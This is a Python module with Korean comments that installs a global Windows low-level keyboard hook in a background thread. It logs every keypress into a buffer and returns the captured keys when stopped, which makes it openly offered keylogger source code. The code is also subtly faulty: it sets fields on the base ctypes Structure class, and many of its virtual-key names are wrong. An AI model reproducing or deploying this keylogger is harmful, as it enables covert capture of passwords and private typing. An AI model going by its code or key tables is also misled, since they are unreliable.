"""키로깅 — Windows WH_KEYBOARD_LL (pywin32)."""
import ctypes
import os
import threading
import time
from collections import deque

_buffer = deque(maxlen=10000)
_hook_handle = None
_hook_thread = None
_running = False

# Windows 전용 (import 시점에 windll 접근)
if os.name == "nt":
    import ctypes.wintypes
    user32 = ctypes.windll.user32
    kernel32 = ctypes.windll.kernel32

    WH_KEYBOARD_LL = 13
    WM_KEYDOWN = 0x0100
    WM_KEYUP = 0x0101
    WM_SYSKEYDOWN = 0x0104
    WM_SYSKEYUP = 0x0105

    KEYBOARD_LLHOOKSTRUCT = ctypes.Structure
    KEYBOARD_LLHOOKSTRUCT._fields_ = [
        ("vkCode", ctypes.wintypes.DWORD),
        ("scanCode", ctypes.wintypes.DWORD),
        ("flags", ctypes.wintypes.DWORD),
        ("time", ctypes.wintypes.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]

    HOOKPROC = ctypes.WINFUNCTYPE(
        ctypes.c_long,
        ctypes.c_long,
        ctypes.wintypes.WPARAM,
        ctypes.wintypes.LPARAM,
    )
else:
    user32 = kernel32 = None
    WH_KEYBOARD_LL = WM_KEYDOWN = WM_KEYUP = WM_SYSKEYDOWN = WM_SYSKEYUP = 0
    KEYBOARD_LLHOOKSTRUCT = HOOKPROC = None


def _key_name(vk: int) -> str:
    names = {
        0x08: "BKSP", 0x09: "TAB", 0x0A: "LF", 0x0D: "CR",
        0x1B: "ESC", 0x20: "SPC", 0x21: "!", 0x22: '"',
        0x25: "LEFT", 0x26: "UP", 0x27: "RIGHT", 0x28: "DOWN",
        0x2D: "DEL", 0x2E: "HOME", 0x2F: "END",
        0x30: "0", 0x31: "1", 0x32: "2", 0x33: "3", 0x34: "4",
        0x35: "5", 0x36: "6", 0x37: "7", 0x38: "8", 0x39: "9",
        0x41: "A", 0x42: "B", 0x43: "C", 0x44: "D", 0x45: "E",
        0x46: "F", 0x47: "G", 0x48: "H", 0x49: "I", 0x4A: "J",
        0x4B: "K", 0x4C: "L", 0x4D: "M", 0x4E: "N", 0x4F: "O",
        0x50: "P", 0x51: "Q", 0x52: "R", 0x53: "S", 0x54: "T",
        0x55: "U", 0x56: "V", 0x57: "W", 0x58: "X", 0x59: "Y",
        0x5A: "Z",
        0x5B: "LBRK", 0x5C: "BSLASH", 0x5D: "RBRK", 0x5E: "CARET",
        0x5F: "UNDER", 0x60: "GRAVE",
        0x61: "F1", 0x62: "F2", 0x63: "F3", 0x64: "F4",
        0x65: "F5", 0x66: "F6", 0x67: "F7", 0x68: "F8",
        0x69: "F9", 0x6A: "F10", 0x6B: "F11", 0x6C: "F12",
        0x90: "RCTRL", 0x91: "LCTRL", 0xA0: "LSHIFT", 0xA1: "RSHIFT",
        0xA2: "LALT", 0xA3: "RALT", 0xA4: "MENU",
        0x01: "CAPS", 0x14: "SHIFT", 0x12: "CTRL", 0x11: "ALT",
    }
    if vk in names:
        return names[vk]
    if 0x30 <= vk <= 0x39:
        return chr(vk)
    if 0x41 <= vk <= 0x5A:
        return chr(vk)
    return f"VK_{vk:02X}"


def _hook_proc(nCode, wParam, lParam):
    if nCode >= 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
        data = ctypes.cast(lParam, ctypes.POINTER(KEYBOARD_LLHOOKSTRUCT)).contents
        _buffer.append(_key_name(data.vkCode))
    return user32.CallNextHookEx(None, nCode, wParam, lParam)


def start():
    """키로깅 시작 (스레드). Windows 전용."""
    global _hook_handle, _hook_thread, _running
    if _running or os.name != "nt":
        return
    _running = True
    _buffer.clear()

    def _run():
        global _hook_handle
        proc = HOOKPROC(_hook_proc)
        _hook_handle = user32.SetWindowsHookExW(
            WH_KEYBOARD_LL, proc, kernel32.GetModuleHandleW(None), 0
        )
        msg = ctypes.wintypes.MSG()
        while _running:
            while user32.GetMessageW(ctypes.byref(msg), None, 0, 0) != 0:
                user32.TranslateMessage(ctypes.byref(msg))
                user32.DispatchMessageW(ctypes.byref(msg))
        if _hook_handle:
            user32.UnhookWindowsHookEx(_hook_handle)
            _hook_handle = None

    _hook_thread = threading.Thread(target=_run, daemon=True)
    _hook_thread.start()


def stop() -> list:
    """키로깅 중지 + 버퍼 반환."""
    global _running
    _running = False
    if _hook_thread:
        _hook_thread.join(timeout=3)
    keys = list(_buffer)
    _buffer.clear()
    return keys


def is_running() -> bool:
    return _running
